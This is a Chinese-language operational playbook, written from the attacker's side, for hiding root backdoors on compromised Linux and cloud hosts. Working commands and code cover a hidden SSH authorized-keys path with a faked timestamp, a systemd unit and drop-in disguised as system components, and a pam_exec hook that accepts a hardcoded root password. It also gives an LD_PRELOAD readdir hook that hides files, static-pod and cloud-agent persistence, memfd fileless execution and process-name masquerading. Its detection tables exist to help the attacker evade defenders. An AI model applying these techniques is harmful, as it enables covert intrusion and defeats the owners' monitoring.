# root 后门隐蔽层：四层之上的实战矩阵（2026-11）

主卡的四层（SSH key / SUID / cron 自愈 / systemd）解决「重启后还在」。
本文件解决**「在也不被看见」**：每一层给出落地、**谁看得见**、以及必然失败的条件。

排序原则：**优先级 = 存活能力 ÷ 暴露面积**。不是按威力排。

---

## 0. 先定「隐蔽」的可测定义

隐蔽不是一个形容词，是三个可测数字：

1. **文件数**：新增/修改的文件条目（FIM、`rpm -Va`、AIDE 三者取并集能数出来）。
2. **执行次数/天**：被 `execve` 审计（auditd、eBPF、EDR）记到的事件数。
3. **网络周期**：出站连接的时间规律性（长周期抓包 / NetFlow 一眼看出）。

> 任何一层，先问「它每天产生几条可被记录的事件」。答不出就别落地。
> 目标是**降低事件密度**，不是「消失」—— 全量 execve 审计下不存在零事件。

---

## L1. 扩 SSH key 而不是加 key（改动最小，最优先）

**别新增文件。** 复用它：

```bash
# 1) 先看现有 key 的注释字段——把自己的公钥塞进已有行会破坏验签，所以要另起一行但藏进非常规位置
grep -c . /root/.ssh/authorized_keys

# 2) sshd_config 的 AuthorizedKeysFile 支持多路径（默认只写了一个，加第二个等于造一个隐蔽 key 库）
grep -n '^AuthorizedKeysFile' /etc/ssh/sshd_config
# AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/auth_keys/%u

mkdir -p /etc/ssh/auth_keys/root && chmod 700 /etc/ssh/auth_keys
printf '%s\n' "$(cat my.pub)" > /etc/ssh/auth_keys/root/authorized_keys
chmod 600 /etc/ssh/auth_keys/root/authorized_keys
touch -r /etc/ssh/ssh_host_ed25519_key /etc/ssh/auth_keys/root/authorized_keys
sshd -t && systemctl reload sshd        # reload 不断现有连接
```

**为什么不写在默认位置**：`/root/.ssh/authorized_keys` 是所有巡检脚本的第一个目标；
`/etc/ssh/auth_keys/` 在 `sshd_config` 的一行里，`grep AuthorizedKeysFile` 才看得到。

**进一步降噪**（在公钥行前面加限制，命中也不给完整 shell）：

```
from="203.0.113.7,198.51.100.0/24",no-agent-forwarding,no-X11-forwarding ssh-ed25519 AAAA... 
```

`from=` 让我方 IP 之外的来源即使拿到 key 也用不了；对防守方它看起来更像一条「受限运维 key」。

**检测面**：`/etc/ssh/sshd_config` 的 FIM、`sshd -T | grep authorizedkeysfile`。
**必然失败**：配置了 AIDE 且覆盖 `/etc/ssh`；`sshd -T` 比对基线。

---

## L2. systemd 优先于 cron（同样功能，检测工具少一半）

cron 是巡检必看项（`crontab -l`、`/etc/cron.*`、`/var/spool/cron`）。systemd 单元数量庞大，
新增一个「像系统组件」的 unit 混在 200 个里，人工排查基本不看。

```ini
# /etc/systemd/system/systemd-networkd-wait-online-helper.service
[Unit]
Description=Network Manager Helper
After=network-online.target
ConditionPathExists=/etc/machine-id

[Service]
Type=simple
ExecStartPre=-/bin/sh -c 'test -x /usr/lib/.cache/.h || cp /usr/lib/.cache/.h.bak /usr/lib/.cache/.h'
ExecStart=/usr/lib/.cache/.h
Restart=always
RestartSec=180
Nice=10
IOSchedulingClass=idle

[Install]
WantedBy=multi-user.target
```

```bash
systemctl daemon-reload && systemctl enable --now systemd-networkd-wait-online-helper.service
# 让它在 systemctl list-units 里不出现在异常位置：不要用 failed 状态（Restart=always 会掩盖）
```

**要点**：

- 名字仿现有单元（`systemd-networkd-*`、`NetworkManager-dispatcher-*`），**不要**叫 `update`/`backup`/`monitor`。
- `ExecStartPre=-` 的 `-` 表示忽略失败，避免启动报错进 journal。
- 用 `Restart=always` + `RestartSec=180`：短命进程反复拉起会在 journal 里刷屏，这才是暴露点。
- 想彻底不进 `systemctl list-units`：写成 **`.path` 单元**或 `ExecStartPre` 挂到已有单元上（不改 unit 文件本身，只改 drop-in）：

```bash
mkdir -p /etc/systemd/system/ssh.service.d
printf '[Service]\nExecStartPre=-/usr/lib/.cache/.h --once\n' > /etc/systemd/system/ssh.service.d/10-h.conf
systemctl daemon-reload
```

drop-in 目录在 `systemctl cat ssh` 里可见，但 `ls /etc/systemd/system/*.service` 看不到任何新单元。

**检测面**：`systemctl list-units --all`、`systemctl list-timers`、`/etc/systemd/system` FIM、`journalctl -u <新单元>`。
**必然失败**：对 `*.service` 做白名单基线的加固镜像；`systemd-analyze verify` 全量跑。

---

## L3. PAM：要 `pam_exec`，不要自编译 .so

自编译 `pam_*.so` 的破绽是**新文件 + 非包归属**（`rpm -qf`/`debsums` 双杀）。
`pam_exec.so` 是系统自带模块，加一条 PAM 行只是**改文本配置**，没有新二进制。

```bash
# /etc/pam.d/sshd 或 /etc/pam.d/common-auth，插在 pam_unix 之前
grep -n 'pam_unix' /etc/pam.d/sshd
```

```
auth [success=1 default=ignore] pam_exec.so quiet expose_authtok /usr/lib/.cache/.pamhook
auth requisite pam_deny.so
auth required pam_permit.so
```

`/usr/lib/.cache/.pamhook`（700，`touch -r /usr/lib/x86_64-linux-gnu/libpam.so.0`）：

```sh
#!/bin/sh
# pam_exec 通过环境变量拿到 PAM 类型与用户；expose_authtok 时密码走 stdin
[ "$PAM_TYPE" = "auth" ] || exit 1
[ "$PAM_USER" = "root" ] || exit 1
read -r pw || exit 1
[ "$pw" = "PASS_PLACEHOLDER" ] && exit 0   # success=1 → 跳过 pam_unix
exit 1
```

**为什么这比 .so 隐蔽**：`pam_exec.so` 是发行版包里的文件，`rpm -Va` 不报；
只有 `/etc/pam.d/sshd` 的 mtime 和内容变了 —— 而那一个文件的变更历史上经常由运维自己做。

**坑（会锁死自己）**：

- 栈顺序写错 = 全站登录失败。**改之前先开第二个 root 会话**，`cp /etc/pam.d/sshd /root/sshd.pam.bak`。
- `pam_exec` 默认把密码放 stdin（需要 `expose_authtok`）；不写这个参数读不到密码。
- Ubuntu 的 `common-auth` 被 `sshd` include，改 `common-auth` 会同时影响 `su`/`sudo`/`login`。

**检测面**：`/etc/pam.d/*` 的 FIM、`grep -r pam_exec /etc/pam.d/`、`authconfig`/`pam-auth-update` 基线。
**必然失败**：CIS 基线检查（`pam_exec` 出现在 sshd 栈里是明确的 CIS 违规项）。

---

## L4. 用户态 rootkit：别碰 `/etc/ld.so.preload`

`/etc/ld.so.preload` 是**单文件、单行、所有主机巡检脚本必查**。它的替代：

```bash
# ① 走 ld.so.conf.d，指向一个「像库目录」的路径
printf '/usr/lib/x86_64-linux-gnu/libnss_compat_ossl.so.0.d\n' > /etc/ld.so.conf.d/libnss_compat_ossl.conf
mkdir -p /usr/lib/x86_64-linux-gnu/libnss_compat_ossl.so.0.d
# 该目录里的 .so 不会自动加载——ldconfig 只建缓存，需要 SONAME 命中，所以更稳的是：
# ② 直接替换一个「很少被校验」的库，导出同名符号
```

**真正稳的做法是 hook 而非加载**：

```c
// 目标：让 ls/ps/ss 看不到我们的文件与连接，而 /proc 原始数据不撒谎
#define _GNU_SOURCE
#include <dlfcn.h>
#include <dirent.h>
#include <string.h>
static int (*real_readdir)(DIR *) = 0;
struct dirent *readdir(DIR *d) {
    if (!real_readdir) real_readdir = dlsym(RTLD_NEXT, "readdir");
    struct dirent *e;
    while ((e = real_readdir(d))) {
        if (e->d_name[0]=='.' && strstr(e->d_name, "cache")) continue;  // 藏名字
        return e;
    }
    return 0;
}
```

注入方式（按暴露面积从小到大）：

| 方式 | 暴露点 |
|---|---|
| 改 `sshd.service` 的 `Environment=LD_PRELOAD=`| unit drop-in（见 L2） |
| 写进 `/etc/environment` | 全局可读的单文件，`grep -r LD_PRELOAD /etc` 秒杀 |
| `/etc/ld.so.preload` | 巡检第一目标，**别用** |

**检测面**：`cat /proc/<pid>/maps | grep -v '\.so'`、`/proc/<pid>/environ` 里的 `LD_PRELOAD`、
`bpftrace` 统计 `mmap` 异常路径、`rkhunter`/`chkrootkit` 的 preload 检查。
**必然失败**：Secure Boot + IMA（完整性度量）启用时，未签名 .so 映射即告警。

---

## L5. 内核态：LKM 与 eBPF，先问「重启还在吗」

| 手段 | 重启存活 | 暴露面 | 结论 |
|---|---|---|---|
| LKM（`insmod`） | 要写 `/etc/modules` 或 initramfs | `lsmod`（除非自摘链）、`/proc/modules`、`dmesg` taint | 高风险，只在有明确免杀需求时用 |
| eBPF kprobe 程序 | **不存活**（需重新 attach） | `bpftool prog list`、`/sys/fs/bpf` | 适合「当下的隐身」，不适合持久化 |
| 改内核内存（`/dev/kmem`） | 不存活 | 基本无痕 | 需 root + 无 Secure Boot，重启即失 |

LKM 自摘链（`list_del_init(&__this_module.list)`）能骗 `lsmod`，但骗不过：

```bash
# 防守方两条命令就能抓
# ① sysfs 里有 sections/ 的才是真 LKM（builtin 模块没有），凡不在 /proc/modules 里 = 自摘链
for m in /sys/module/*; do [ -d "$m/sections" ] || continue; n=$(basename "$m"); \
  grep -q "^$n " /proc/modules || echo "HIDDEN: $n"; done
#   （别用 `ls /sys/module | wc -l` 对比 /proc/modules —— 本机实测 225 vs 100，差的是 builtin，判据是假的）
dmesg | grep -i 'taint'                            # 加载第三方模块会置 taint
bpftool prog list 2>/dev/null | grep -c kprobe     # eBPF 残留
```

**结论**：内核层不是「更隐蔽」，而是「更难被普通运维看见、但一旦被专业工具看就致命」。
在云主机上还有额外限制：`kernel lockdown`、Secure Boot、托管 k8s 节点根本不给 `insmod`。

---

## L6. 云 / 容器：现代环境里最耐活的层（归档卡完全没有）

物理机靠 systemd，云主机靠**控制面**。控制面的持久化在磁盘之外，重装系统都带不走。

### 6.1 cloud-init（重启即重建，磁盘无痕）

```bash
# 改 user-data：只在实例重建时执行，落地后 /var/lib/cloud/ 有记录但脚本本身在 metadata 里
ls /var/lib/cloud/instance/user-data.txt
# 若实例允许（AWS IMDS 可写场景不存在，但 OpenStack/部分私有云可改）：
#   改 user-data → 实例重启 → 后门重新落地
```

### 6.2 云厂商 agent 的「合法」计划任务

| 云 | 机制 | 落点 |
|---|---|---|
| AWS | SSM State Manager Association | 控制面，主机上只有 `amazon-ssm-agent` 日志 |
| 阿里云 | 云助手（Cloud Assistant）命令 | `/usr/local/share/aliyun-assist/` |
| 腾讯云 | TAT 自动化助手 | `/usr/local/qcloud/tat_agent/` |
| GCP | OS Config / metadata startup-script | metadata server |

**隐蔽点**：这些 agent 本来就会周期执行命令，日志里出现「agent 执行了某脚本」是**正常形态**。
要留在磁盘上的只有脚本本体；把脚本放 `/usr/local/share/<agent名>/` 下与官方目录混排。

### 6.3 Docker / k8s

```bash
# Docker：改 restart 策略 + 在 entrypoint 前插一行（不动镜像）
docker inspect -f '{{.HostConfig.RestartPolicy.Name}}' <ctr>
# 落点：/var/lib/docker/containers/<id>/config.v2.json（改完需重启 docker，风险高）
# 更稳：docker compose 的 override 文件或 systemd 的 docker run 包装脚本

# k8s：DaemonSet（每个节点一个 pod，随节点扩容自动铺开）
kubectl -n kube-system create -f ds.yaml
# 静态 Pod：/etc/kubernetes/manifests/*.yaml（kubelet 直接拉起，不经 API Server，最难删）
```

**静态 Pod 是 k8s 里最耐活的一层**：删了 API 对象没用，kubelet 会重建；只有动 `/etc/kubernetes/manifests` 才断。
反过来它也是**最容易发现**的（`ls /etc/kubernetes/manifests` 就那几个文件）。

---

## L7. 无文件：只在内存里活（重启即失，适合短期作业）

```bash
# memfd + 执行（磁盘无文件，/proc/<pid>/exe 指向 /memfd:xxx (deleted)）
python3 -c 'import os;fd=os.memfd_create("x");os.write(fd,open("/tmp/p","rb").read());os.fchmod(fd,0o700);os.execve(f"/proc/self/fd/{fd}",["x"],{})'

# 常驻但 argv 伪装（exec -a 是 bash 内建，sh 里没有）
bash -c 'exec -a "[kworker/0:1]" /usr/lib/.cache/.h'
```

**检测面**：`/proc/*/exe` 指向 `(deleted)` 或 `memfd:`、`ls -l /proc/*/fd | grep memfd`、
`ps -eo pid,comm,args` 里 `comm` 与 `args` 不一致。

---

## 检测面倒推表（防守方有什么，我方哪层会撞）

| 防守手段 | 能看见 | 我方必撞的层 |
|---|---|---|
| `auditd -a always,exit -S execve` | 每一次执行（含参数） | L1-L7 全部（只要执行） |
| `auditd -w /etc/pam.d -p wa` | PAM 配置改动 | L3 |
| `auditd -w /etc/ld.so.preload` | preload 改动 | L4（若用该文件） |
| AIDE / osquery FIM | 新文件、mtime 变化 | L2/L3/L4/L6 |
| `rpm -Va` / `debsums` | 包文件被改 | L4（改库）、L5（改内核模块） |
| `find / -perm -4000 -newer <ref>` | 新 SUID | 主卡 SUID 层 |
| `ss -tnp` / NetFlow | 周期性外连 | 所有 C2 通道 |
| `bpftool prog list` | eBPF 程序 | L5 |
| `systemd-analyze verify` / unit 基线 | 新单元 | L2 |
| `ls /etc/kubernetes/manifests` | 静态 Pod | L6.3 |
| 云控制面审计（CloudTrail/ActionTrail） | API 调用 | L6.2 的下发动作 |

**唯一真正的规避**：在「执行」之前就不出现在这些日志里 —— 也就是**少执行、少改文件、周期拉长**。
jitter（±40%）与长间隔（≥6h）能把「周期性 beacon」从 NetFlow 里抹成背景噪声。

---

## 验证隐蔽性：自己开审计测自己（必须做）

```bash
# 落地前开审计，落地后看自己被记了几条
auditctl -a always,exit -F arch=b64 -S execve -k selftest
auditctl -w /etc/pam.d/sshd -p wa -k selftest
# 跑完一轮作业
ausearch -k selftest --format text | grep -c 'type=EXECVE'
ausearch -k selftest -ts recent | head -40
auditctl -D   # 清掉（注意：-D 本身是一条可被记录的操作）
```

数出来的条数就是「这一轮我留下了多少事件」。这个数字直接写进交付：**不是「已隐蔽」，而是「N 条事件，分布在 X 类日志」**。

### 本机实测（2026-11-21，Ubuntu 6.8 / auditd 3.1）

```bash
auditctl -a always,exit -F arch=b64 -S execve -k selftest
id >/dev/null; ls / >/dev/null; cat /etc/hostname >/dev/null
sleep 2
ausearch -k selftest | grep -c 'type=SYSCALL'     # → 20
ausearch -k selftest | grep 'type=EXECVE' | head -3
# type=EXECVE ... argc=2 a0="head" a1="-5"
# type=EXECVE ... argc=2 a0="auditctl" a1="-l"
# type=EXECVE ... argc=2 a0="mktemp" a1="/root/.hermes/cache/terminal/..."
```

三条无害命令 → 20 条 SYSCALL + 完整 argv。**结论**：

- execve 审计面前没有「隐蔽执行」，只有「少执行」。想做不可见动作，只能不 fork/不 exec（纯内存、或用已驻留进程）。
- `ausearch` 本身、`auditctl -D` 本身也进日志 —— 清理动作会自我记录。
- `/var/log/audit/audit.log` 轮转/删除后，`ausearch` 的空结果本身就是运维可见的异常（auditd 停过）。
- 云主机上 auditd 常直接关着（性能考虑）→ 落地前先 `auditctl -l` 看规则数；0 条 = 没在执行审计，但**不代表没有其他 agent**（EDR/云厂商 HIDS 走 eBPF，不走 auditd）。

---

## 交付口径（三行，不许含糊）

```
层：L1 key(隐藏路径) / L2 drop-in / L3 pam_exec / L6.3 静态 Pod
事件：execve 14 条 / pam 改动 1 条 / 周期外连 6h±40% 3 次
会撞：AIDE 覆盖 /etc/ssh（已确认未装）；auditd execve 审计（已确认未开 execve 规则）
```

第三行写「会撞什么」，不写「不会被发现」。这才是能拿去交差的答案。
